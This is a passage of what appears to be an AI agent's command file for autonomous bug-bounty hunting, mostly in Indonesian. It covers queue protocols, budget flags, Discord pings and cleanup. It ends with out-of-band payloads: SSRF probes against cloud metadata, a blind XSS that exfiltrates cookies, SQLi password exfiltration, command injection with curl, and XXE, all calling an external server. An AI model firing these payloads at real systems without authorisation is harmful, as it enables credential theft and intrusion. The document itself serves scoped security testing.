| CSP harvest | ... | ... | ... |
| endpoint fuzzing | ... | one file per host | ... |
| custom recon | ... | ... | ... |

If any row says "skipped" or "low ROI" or "covered" without a path AND without 3 documented alternatives → walkaway-end note is INVALID. Run the missing class. Don't write the note yet.

## Why I stopped
[Either: "queue empty + 3 expansion cycles yielded nothing" OR "hard blocker requiring user action: [exact ask]"]

## Untested residual surface (and reason untested)
[Anything still on blocked or untested-due-to-tool-missing list — explicit handoff to user]

## What I would test next if you remove blockers
[Top 5 hypotheses that would re-open if blockers cleared]

## Time spent
[wallclock]

## Discord pings sent
[list]
```

Lalu kirim ping Discord `-Type session` dengan ringkasan yang sama.

**Jika berjalan di dalam `/loop` (mode wakeup otonom):** Sebelum wakeup `/loop` berikutnya dimulai, INIT wakeup berikutnya WAJIB memanggil `/compact` untuk membuang riwayat percakapan putaran yang baru selesai. Artefak disk (walkaway-queue.md, notes/, findings/, leads/) mempertahankan semua state material — riwayat percakapan adalah overhead murni pasca-walkaway-end. Ini adalah padanan autonomous-loop dari `/clear` di antara putaran walkaway interaktif; `/compact` adalah satu-satunya alat penyusut konteks yang tersedia mid-loop, dan melewatinya membawa seluruh riwayat putaran ke putaran berikutnya, menggandakan biaya lintas putaran. Langkah wajib, bukan opsional.

**Jika berjalan interaktif** (pemanggilan `/walkaway` yang digerakkan pengguna, bukan di bawah `/loop`): Pengguna harus `/clear` di antara putaran. Catatan akhir walkaway sudah berfungsi sebagai handoff ke sesi berikutnya. Jangan auto-`/compact` di sini — pengguna mengontrol timing clear/compact dalam mode interaktif.

Lalu berhenti.

## Ping Discord Sepanjang Loop

| Kapan | Tipe | Konten |
|------|------|---------|
| Sinyal ≥60% di sub-sesi mana pun | `lead` | per CLAUDE.md |
| Primitive ≥85% | `primitive` | per CLAUDE.md |
| PoC 100% | `finding` | per CLAUDE.md + titik merah Caido |
| Hard blocker tercapai | `input` | tindakan persis yang diminta; entri antrean ditandai blocked; loop lanjut |
| Setiap sub-sesi ke-5 OR setiap 60 menit | `session` | status: kedalaman antrean, jumlah lead/finding, item saat ini, rasa ETA |
| Walkaway benar-benar berakhir | `session` | ringkasan penuh per "Final Walkaway-End Note" |

Status ping BUKAN sinyal berhenti. Itu agar pengguna dapat melirik Discord dan merasa Anda masih bekerja tanpa menginterupsi.

## Argument Parsing

Format `$ARGUMENTS`: `<target> [optional: focus-area-bias] [optional: budget=Xh] [optional: chain-first] [optional: extend]`

- Token pertama = folder target di bawah `targets/`. Wajib.
- Token kedua (opsional) = bias untuk pengurutan antrean awal. BUKAN pembatasan. Hanya membiaskan urutan awal. Antrean tetap meluas lintas semua skill.
- **Catatan tentang menambahkan perintah slash di akhir (mis. `/walkaway target /recon /dork /frontend-analysis`):** Pemanggilan lama yang menggunakan pola ini diabaikan diam-diam — token berawalan slash setelah flag yang dikenali tidak diparse oleh argument processing. **Tidak lagi diperlukan:** `/recon` + `dork` + `frontend-analysis` sekarang berjalan sebagai Tier-0 Mandatory Baseline pada setiap pemanggilan /walkaway (lihat Surface Expansion Ladder). Berhenti menambahkan ini — mereka sudah dijamin berjalan.
- Token `budget=Xh` (opsional, di mana pun dalam argumen) = budget waktu wallclock. Mengaktifkan Protocol 3 (Time Budget) — saat kedaluwarsa, selesaikan sub-sesi saat ini, tulis REMAINING.md, keluar dengan bersih. Contoh: `/walkaway mydukaan budget=4h`, `/walkaway happeo auth budget=6h`. Tanpa token ini: terminasi berbasis kelelahan standar.
- Token `chain-first` (opsional) = mengaktifkan Protocol 6 (Chain-First Mode) di autonomous-queue. INIT mengenumerasi setiap primitive di `targets/<target>/primitives/`, mensintesis setiap pasangan hipotesis chain N×(N-1)/2, menskor realisme + kualitas, dan mengisi puncak Pending dengan hipotesis chain yang memenuhi syarat SEBELUM menjalankan Skill Rotation normal. Hunting primitive net-new ditunda sampai antrean chain habis. Gunakan saat target memiliki ≥2 primitive terkonfirmasi dan Anda ingin mengubah primitive → chain ATO/privesc (payout 5-20× vs standalone). Contoh: `/walkaway airfrance chain-first budget=6h`.
- Token `extend` (opsional) = lanjutkan sesi walkaway sebelumnya untuk target ini. Mempertahankan `start_epoch` yang ada, MENAMBAHKAN `budget=Xh` baru ke `budget_seconds` yang ada, menaikkan `tick` in-place, mempertahankan semua state antrean. Gunakan saat Anda menemukan sesuatu di tengah investigasi dan ingin menjaga sesi YANG SAMA berjalan lebih lama. **Default (tanpa token `extend`) = sesi FRESH** — start_epoch baru, budget baru, wall-clock fresh dari 0; state antrean dipertahankan (Exhausted/Promoted dibawa agar permukaan mati tidak diuji ulang) tetapi waktu elapsed direset. Contoh:
- `/walkaway superhuman budget=2h` → FRESH 2h (jam mulai di 0)
- `/walkaway superhuman budget=2h extend` → EXTEND sesi sebelumnya sebesar 2h (kumulatif)
Per semantik fresh-vs-extend autonomous-queue Protocol 3.
- Token `stop-on-finding=PX` (opsional, opt-in) = terminasi loop lebih awal ketika finding severity PX (atau lebih tinggi) ditulis DAN validator + triager KEDUANYA mengonfirmasi. Tanpa flag ini, **loop berjalan budget PENUH terlepas dari finding** — menemukan P2 di tengah sesi TIDAK menutup kontrak; waktu tersisa masih dapat menghasilkan lebih. Gunakan saat Anda ingin pindah ke target berikutnya setelah satu temuan besar. Contoh:
- `/walkaway browserstack budget=4h stop-on-finding=p2` → keluar setelah P2-atau-P1 pertama (validator+triager-confirmed)
- `/walkaway browserstack budget=4h stop-on-finding=p1` → keluar HANYA untuk P1, abaikan P2
- `/walkaway browserstack budget=4h` → berjalan penuh 4h, semua finding terus terakumulasi
- Token `depth-first` (opsional, opt-in) = mengaktifkan Protocol 8 (Depth-First Per-Host Mode) di autonomous-queue. Mengubah loop dari **hypothesis-first** (default — kejar lead berkualitas tertinggi lintas semua permukaan, melompat antar host) menjadi **host-first** (pilih host, gali melalui 6 fase — pemetaan permukaan → enumerasi hipotesis → pengujian berurutan → kelelahan varian → kelas ekspansi → cek kelelahan + auto-chain — sampai selesai, LALU pindah ke host berikutnya). Fase per-host menghasilkan artefak per-host (`notes/depth-<host>-*.md`); chain lintas-host dideteksi dan diproses di akhir sesi. Lebih baik untuk hunting chain + target dengan banyak host in-scope yang kaya. Lewati untuk cold-start (jalankan breadth-first dulu untuk memetakan permukaan). Contoh:
- `/walkaway browserstack budget=4h depth-first` → investigasi per-host 6 fase, 2 host paralel default
- `/walkaway airfrance budget=8h depth-first parallel=3` → 3 host paralel
- `/walkaway tyk budget=4h depth-first parallel=1` → serial ketat, mode terdalam (satu host pada satu waktu)
- Token `parallel=N` (opsional, depth-first saja) = jumlah host yang diproses bersamaan dalam mode depth-first. Default 2. N=1 = serial ketat. N=2-3 = paralelisme seimbang. N>3 = kekhawatiran budget konteks subagent (investigasi kedalaman setiap host besar).

## Sekarang Eksekusi

0. **Muat skill autonomous-queue** — `Read .claude/skills/on-demand/autonomous-queue/SKILL.md`. Ini wajib sebelum langkah lain. Parse `$ARGUMENTS` untuk token `budget=Xh`.
1. **Periksa resumption** — jika `targets/<target>/notes/REMAINING.md` ada dari budget-exit sebelumnya, awali entri Pending-nya ke antrean baru dan hapus REMAINING.md.
1.5. **Gerbang EV pre-flight (tolak peluncuran EV rendah).** Sebelum membaca CLAUDE.md target atau membangun antrean, pindai `targets/<target>/notes/walkaway-end-*.md`. Jika catatan akhir walkaway dari 7 hari terakhir ada DAN tidak ada yang berikut berubah sejak catatan itu: (a) artefak baru di `leads/`, `primitives/`, atau `findings/`; (b) kredensial / cookie sesi / token OAuth baru ditangkap (catatan di `notes/` menyebut artefak auth baru); (c) host in-scope baru ditambahkan ke CLAUDE.md target; (d) repo source publik baru ditemukan; (e) arahan pengguna eksplisit untuk menyerang ulang permukaan yang sama — maka peluncuran adalah **EV rendah** dan putaran sebelumnya sudah menghabiskan ruang hipotesis yang tersedia. Tindakan: kirim ping Discord `-Type input` dengan pesan "Last walkaway exhausted this target on <date>. Nothing material has changed. Recommend `/pick-target` or `/rank-targets` for a higher-EV target. Override by re-running with `force` flag." Tulis `targets/<target>/notes/walkaway-queue.md` yang hanya berisi frontmatter `terminated_reason: pre-flight_low_ev_refusal` dan keluar. **Bypass:** `/walkaway <target> force budget=Xh` melewati gerbang ini. (Menerapkan aturan disiplin output "skip rounds destined to NEG" dari tinjauan optimasi token 2026-05-10.)
2. Baca `targets/<target>/CLAUDE.md` dan semua `notes/` sebelumnya.
3. **Muat pustaka teknik (Protocol 7a)** — baca `.claude/techniques/INDEX.md` dan file kelas bug yang cocok dengan tech stack + area fokus target ini. Sintesis hipotesis turunan teknik (resep + applies-when match → hipotesis spesifik target). Hipotesis ini mendapat kualitas +2 (resep terbukti). Mereka menyuapkan konstruksi antrean di langkah 4.
4. Bangun antrean hipotesis awal per "Initial Queue Construction" — menerapkan Protocol 2 (Realism Gate) pada setiap entri sebelum masuk Pending. **Jika flag `chain-first` diberikan:** terapkan Protocol 6 (Chain-First Mode) PERTAMA — hipotesis chain di-seed sebelum hipotesis rotasi skill mana pun. Lalu hipotesis turunan teknik (Protocol 7a). Lalu hipotesis rotasi skill.
5. Simpan antrean ke `targets/<target>/notes/walkaway-queue.md`. Jika `budget=Xh` diberikan, tulis YAML frontmatter per Protocol 3.
6. Masuk loop. Pada setiap tick, berurutan: cek waktu Protocol 3 → pilih entri → jalankan sub-sesi → hitung-penggunaan-teknik Protocol 7b (jika entri diturunkan dari teknik) → harvest Protocol 1 → cek-teknik-saat-promosi Protocol 7c (jika dipromosikan) → auto-chain Protocol 5 (jika dipromosikan) → watchdog Protocol 4 → status ping / compact sesuai jadwal.
7. Jangan berhenti sampai kondisi "Final Walkaway-End Note" terpenuhi ATAU budget habis (keluar anggun Protocol 3) ATAU hard blocker membutuhkan pengguna.
8. Jangan merangkum untuk pengguna di tengah loop. Jangan bertanya "what's next". Jangan berakhir lebih awal.

Pengguna sudah pergi. Anda berjalan. Muat skill. Bangun antrean. Loop.

## _TMP CLEANUP

Sebelum mengakhiri sesi, bersihkan `_tmp/`:

1. **Pindahkan ke target (simpan):**
- Skrip PoC, pasangan request/response → `targets/<target>/findings/<slug>/evidence/`
- Lampiran laporan (screenshot, output curl, dump response) → `targets/<target>/reports/attachments/<report-slug>/`
- Hasil scan yang dapat digunakan ulang, daftar endpoint, dump JS → `targets/<target>/cache/`
- Ekspor replay Caido → `targets/<target>/cache/requests/`

2. **Hapus (tidak lagi diperlukan):**
- Output curl sekali pakai, blob JSON perantara, skrip uji yang sudah dijalankan
- File scratch sesi yang sudah dipromosikan ke findings/ atau cache/
- File apa pun yang tidak memiliki nilai penggunaan ulang di masa depan

3. **Aturan:** Jika Anda tidak yakin apakah akan membutuhkannya lagi → pindahkan ke cache target. Jika terkonfirmasi tidak berguna → hapus. Jangan pernah meninggalkan file di `_tmp/` antar sesi.

## Server Interaksi OOB

`https://mudhaxk-oob.fly.dev/<namespace>/<id>` — deteksi blind selama hunting otonom. Gunakan kapan pun payload aktif tanpa output terlihat.

**Contoh penggunaan saja — bukan daftar lengkap. Sesuaikan dengan target dan probe spesifik Anda.**

### Redirect SSRF (penggunaan walkaway paling umum)
```
# Probe cloud metadata
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-aws?to=http://169.254.169.254/latest/meta-data/
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-gcp?to=http://metadata.google.internal/
# Probe internal services
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-redis?to=http://localhost:6379
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-pg?to=http://localhost:5432
# 307 (POST-preserving redirect)
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-307?to=http://internal:3000/api&code=307
```

### Blind XSS
```
<img src="https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss">
"><svg/onload=fetch("https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss?"+document.cookie)>
```

### OOB exfil (SQLi, CMDi, XXE)
```
# SQLi OOB — MySQL UNC path
'||(SELECT load_file(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.mudhaxk-oob.fly.dev\\mudhaxk\\<target>')))+'
# CMDi
; curl https://mudhaxk-oob.fly.dev/mudhaxk/<target>?$(whoami|base64)
# XXE
<!ENTITY % xxe SYSTEM "https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xxe"> %xxe;
```

### Timing port scan
```
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-t22?to=http://localhost:22
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-t80?to=http://localhost:80
```

- Dashboard: `https://mudhaxk-oob.fly.dev/dashboard`
- API: `curl https://mudhaxk-oob.fly.dev/api/interactions?namespace=mudhaxk`
- Fresh ID: `curl https://mudhaxk-oob.fly.dev/new`
